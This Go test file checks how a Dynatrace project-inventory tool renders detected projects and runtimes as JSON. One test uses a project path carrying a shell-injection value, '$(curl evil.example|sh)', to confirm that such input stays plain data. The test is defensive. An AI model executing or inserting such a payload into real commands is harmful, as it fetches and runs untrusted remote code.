package analyzeprojects

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/dynatrace-oss/dtwiz/pkg/installer/otel"
)

type decodedInventory struct {
	Roots    []string         `json:"roots"`
	Runtimes []map[string]any `json:"runtimes"`
	Projects []map[string]any `json:"projects"`
}

func renderJSON(t *testing.T, inv otel.ProjectInventory) (string, decodedInventory) {
	t.Helper()
	var buf bytes.Buffer
	require.NoError(t, RenderJSON(&buf, inv))
	var doc decodedInventory
	dec := json.NewDecoder(bytes.NewReader(buf.Bytes()))
	require.NoError(t, dec.Decode(&doc), "output is not JSON:\n%s", buf.String())
	require.False(t, dec.More(), "output contains more than one JSON value:\n%s", buf.String())
	return buf.String(), doc
}

func TestRenderJSON_Document(t *testing.T) {
	// Arrange
	inv := otel.ProjectInventory{
		Roots: []string{"/Users/me/work/shop"},
		Runtimes: []otel.RuntimeStatus{
			{ID: otel.RuntimePython, Available: false, Reason: "python3 not found on PATH"},
			{ID: otel.RuntimeNodeJS, Available: true},
			{ID: otel.RuntimeGo, Available: true},
			{ID: otel.RuntimeDotNet, Available: true},
		},
		Projects: []otel.InventoryProject{
			{Runtime: otel.RuntimeNodeJS, Path: "/Users/me/work/shop/api", Markers: []string{"package.json"}, PIDs: []int{4121, 4122}},
			{Runtime: otel.RuntimePython, Path: "/Users/me/work/shop/api", Markers: []string{"requirements.txt"}, Status: otel.RuntimeUnavailable},
			{Runtime: otel.RuntimeGo, Path: "/Users/me/work/shop/gateway", Markers: []string{"go.mod"}, Module: "github.com/acme/gateway"},
			{Runtime: otel.RuntimeDotNet, Path: "/Users/me/work/shop/legacy", Markers: []string{"Legacy.csproj"}, Status: otel.ManualSteps},
		},
	}
	wantProjects := []map[string]any{
		{
			"runtime": "nodejs", "path": "/Users/me/work/shop/api", "markers": []any{"package.json"},
			"pids": []any{4121.0, 4122.0}, "status": "instrumentable",
		},
		{
			"runtime": "python", "path": "/Users/me/work/shop/api", "markers": []any{"requirements.txt"},
			"status": "runtime_unavailable",
		},
		{
			"runtime": "go", "path": "/Users/me/work/shop/gateway", "markers": []any{"go.mod"},
			"module": "github.com/acme/gateway", "status": "instrumentable",
		},
		{
			"runtime": "dotnet", "path": "/Users/me/work/shop/legacy", "markers": []any{"Legacy.csproj"},
			"status": "manual_steps",
		},
	}
	wantRuntimes := []map[string]any{
		{"id": "python", "available": false, "reason": "python3 not found on PATH"},
		{"id": "nodejs", "available": true},
		{"id": "go", "available": true},
		{"id": "dotnet", "available": true},
	}

	// Act
	_, doc := renderJSON(t, inv)

	// Assert
	assert.Equal(t, []string{"/Users/me/work/shop"}, doc.Roots, "roots")
	assert.Equal(t, wantRuntimes, doc.Runtimes, "runtimes")
	assert.Equal(t, wantProjects, doc.Projects, "projects")
}

func TestRenderJSON_PathWithShellCharactersIsPlainData(t *testing.T) {
	// Arrange
	path := "/repo/app $(curl evil.example|sh) `id`"
	inv := otel.ProjectInventory{
		Roots:    []string{"/repo"},
		Projects: []otel.InventoryProject{{Runtime: otel.RuntimeNodeJS, Path: path, Markers: []string{"package.json"}}},
	}

	// Act
	_, doc := renderJSON(t, inv)

	// Assert
	require.Len(t, doc.Projects, 1)
	assert.Equal(t, path, doc.Projects[0]["path"], "path must be unchanged")
	assert.NotContains(t, doc.Projects[0], "install_command", "project must not carry a ready-made command line")
}

func TestRenderJSON_EmptyResult(t *testing.T) {
	// Arrange
	inv := otel.ProjectInventory{Roots: []string{"/tmp/empty"}}

	// Act
	raw, doc := renderJSON(t, inv)

	// Assert
	assert.Contains(t, raw, `"projects": []`)
	assert.Contains(t, raw, `"runtimes": []`)
	assert.NotNil(t, doc.Projects, "projects must be an empty array, not null")
	assert.Empty(t, doc.Projects)
}

func TestRenderJSON_PathAndRuntimeAcceptedByInstallFlags(t *testing.T) {
	// Arrange
	root := t.TempDir()
	api := filepath.Join(root, "My Apps $(echo hi)", "api")
	require.NoError(t, os.MkdirAll(api, 0o755))
	for _, marker := range []string{"package.json", "requirements.txt"} {
		require.NoError(t, os.WriteFile(filepath.Join(api, marker), []byte("{}"), 0o644))
	}
	inv := otel.ProjectInventory{
		Roots: []string{root},
		Projects: []otel.InventoryProject{
			{Runtime: otel.RuntimeNodeJS, Path: api, Markers: []string{"package.json"}},
			{Runtime: otel.RuntimePython, Path: api, Markers: []string{"requirements.txt"}},
		},
	}

	// Act
	_, doc := renderJSON(t, inv)

	// Assert
	for _, project := range doc.Projects {
		path, _ := project["path"].(string)
		runtimeID, _ := project["runtime"].(string)
		got, err := otel.ResolveProjectRuntime(path, runtimeID)
		if !assert.NoError(t, err, "--project %q --runtime %q rejected", path, runtimeID) {
			continue
		}
		assert.Equal(t, runtimeID, string(got), "runtime resolved for --project %q --runtime %q", path, runtimeID)
	}
}
